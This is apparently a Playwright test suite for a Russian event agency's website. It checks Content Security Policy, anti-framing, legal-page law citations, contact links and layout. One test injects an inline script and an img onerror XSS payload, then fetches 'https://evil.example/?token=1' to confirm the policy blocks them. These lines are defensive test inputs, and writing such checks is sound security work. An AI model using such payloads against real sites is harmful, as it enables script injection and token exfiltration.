import { expect, test } from "@playwright/test";
import { stubTurnstile } from "./turnstile";

/** TC-BS-123…TC-BS-127 · BS-R77…BS-R80 · SC-BS-45…47: safety, legal pages, every way to reach the agency. */
const OK = { "access-control-allow-origin": "*", "access-control-allow-headers": "*" };

test("TC-BS-124 the pages work under the security policy and foreign code does not run", async ({ page }) => {
  const broken: string[] = [];
  page.on("console", m => { if (/Content Security Policy/i.test(m.text())) broken.push(m.text()); });
  await stubTurnstile(page);
  await page.route(/supabase\.co\//, r => r.fulfill({ json: [], headers: OK }));
  for (const path of ["./", "lang-en.html", "lang-it.html", "privacy.html", "consent.html", "terms.html", "admin.html"]) {
    await page.goto(path);
    await expect(page.locator('meta[http-equiv="Content-Security-Policy"]')).toHaveCount(1);
    await page.waitForTimeout(400);
    expect(broken, path).toEqual([]);
    await page.evaluate(() => {
      const code = document.createElement("script");
      code.textContent = "window.hacked = true";
      document.body.append(code);
      const img = document.createElement("div");
      img.innerHTML = '<img src="x" onerror="window.hacked = true">';
      document.body.append(img);
    });
    await expect.poll(() => broken.length, path).toBeGreaterThan(1);
    expect(await page.evaluate(() => "hacked" in window), path).toBe(false);
    // stolen data has nowhere to go
    expect(await page.evaluate(() => fetch("https://evil.example/?token=1").then(() => "sent", () => "refused")), path).toBe("refused");
    broken.length = 0;
  }
});

test("TC-BS-125 another page cannot show the cabinet inside itself", async ({ page }) => {
  await page.goto("privacy.html");
  await page.evaluate(() => { const f = document.createElement("iframe"); f.id = "trap"; f.src = "admin.html"; document.body.append(f); });
  const trap = page.frameLocator("#trap");
  await expect(trap.locator("body")).toHaveText("Кабинет открывается только в отдельной вкладке.");
  await expect(trap.locator("button")).toHaveCount(0);
});

test("TC-BS-126 the legal pages name the company, lead to each other and hide empty lines", async ({ page }) => {
  for (const [path, title] of [["privacy.html", "Политика обработки персональных данных"], ["consent.html", "Согласие на обработку персональных данных"], ["terms.html", "Правила сайта"]] as const) {
    await page.goto(path);
    await expect(page.locator("h1")).toHaveText(title);
    await expect(page.locator("main")).toContainText("ООО «Best Sound»");
    for (const cell of await page.locator("main td").allTextContents()) expect(cell.trim()).not.toBe("");
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
    await expect(page.locator('footer a[href$="terms.html"]')).toBeVisible();
    for (const other of ["privacy.html", "consent.html"]) if (other !== path) await expect(page.locator(`main a[href$="${other}"]`).first()).toBeVisible();
  }
});

/** TC-BS-128 · BS-R81: the legal pages are built on articles of the law and give a link to every act they rely on. */
test("TC-BS-128 the legal pages refer to the law", async ({ page }) => {
  const need = {
    "privacy.html": ["ч. 2 той же статьи", "п. 1 ч. 1 ст. 6", "ч. 7 ст. 14", "ч. 5.1 ст. 21", "ч. 3.1 ст. 21", "ст. 12 Закона", "№ 253", "№ 1119", "Brevo"],
    "terms.html": ["ч. 2 ст. 10", "ст. 437", "ст. 432", "ст. 1229", "ст. 1274", "ст. 15.7", "ст. 1212", "272.1", "п. 2 ст. 17"],
    "consent.html": ["ст. 9", "п. 1 ч. 1 ст. 6", "ст. 12 Закона", "ч. 5 ст. 21"]
  };
  for (const [path, parts] of Object.entries(need)) {
    await page.goto(path);
    for (const part of parts) await expect(page.locator("main")).toContainText(part);
    // nothing the company has not confirmed may be stated as done
    await expect(page.locator("main")).not.toContainText(/уведомление (подано|направлено)|включён в реестр операторов/i);
  }
  for (const [path, count] of [["privacy.html", 2], ["terms.html", 8]] as const) {
    await page.goto(path);
    const links = page.locator('.laws a[href^="https://www.consultant.ru/document/cons_doc_LAW_"]');
    await expect(links).toHaveCount(count);
  }
});

for (const path of ["./", "lang-en.html", "lang-it.html"]) {
  test(`TC-BS-127 every contact of the agency's own site on ${path}`, async ({ page }) => {
    await stubTurnstile(page);
    await page.route(/supabase\.co\/rest\//, r => r.fulfill({ json: r.request().url().includes("site_content") ? [{ key: "contactPhone", value: "8 900 111-22-33" }] : [], headers: OK }));
    await page.goto(path);
    const box = page.locator("#contacts");
    // a phone changed in the cabinet reaches the call and both messengers
    for (const href of ["tel:+79001112233", "https://t.me/+79001112233"]) await expect(box.locator(`a[href="${href}"]`)).toBeVisible();
    await expect(box.locator('a[href^="https://wa.me/79001112233"]')).toBeVisible();
    for (const start of ["mailto:", "https://vk.com/the.best.sound", "https://www.instagram.com/best.julia/"]) await expect(box.locator(`a[href^="${start}"]`)).toBeVisible();
    await expect(box.locator(".contact-note")).toContainText("Meta");
    for (const tile of await box.locator(".contact-tile").all()) expect((await tile.boundingBox())!.height).toBeGreaterThanOrEqual(44);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
  });
}

/** TC-BS-129 · BS-R37 · SC-BS-20: the form does not ask for a budget, and no text says that it does. */
test("TC-BS-129 no budget in the form and in the documents", async ({ page }) => {
  await stubTurnstile(page);
  for (const path of ["./", "lang-en.html", "lang-it.html"]) {
    await page.goto(path);
    await expect(page.locator('#requestForm [name="budget"]')).toHaveCount(0);
    await expect(page.locator("#request")).not.toContainText(/бюджет|budget/i);
    const [city, date] = await Promise.all(["#rfCity", "#rfDate"].map(async id => (await page.locator(id).boundingBox())!));
    expect(Math.abs(city.width - date.width)).toBeLessThan(2);
    expect(Math.abs(city.y - date.y)).toBeLessThan(3);
  }
  for (const path of ["privacy.html", "consent.html"]) {
    await page.goto(path);
    await expect(page.locator("main")).not.toContainText(/бюджет/i);
  }
});

/** TC-BS-130 · BS-R82 · SC-BS-49: search, language, then the red button at the right edge. */
test("TC-BS-130 the request button closes the header", async ({ page }, info) => {
  test.skip(info.project.name !== "desktop", "the button is in the header from 1100 px");
  await stubTurnstile(page);
  for (const width of [1440, 1100]) for (const path of ["./", "lang-en.html", "lang-it.html"]) {
    await page.setViewportSize({ width, height: 900 });
    await page.goto(path);
    const boxes = await Promise.all([".nav-links", "#searchToggle", ".nav-actions .lang", ".nav-cta"].map(async s => (await page.locator(s).boundingBox())!));
    for (let i = 1; i < boxes.length; i++) expect(boxes[i].x).toBeGreaterThanOrEqual(boxes[i - 1].x + boxes[i - 1].width);
    const edge = await page.locator(".nav-inner").evaluate(e => e.getBoundingClientRect().right);
    expect(Math.abs(boxes[3].x + boxes[3].width - edge)).toBeLessThan(3);
  }
});
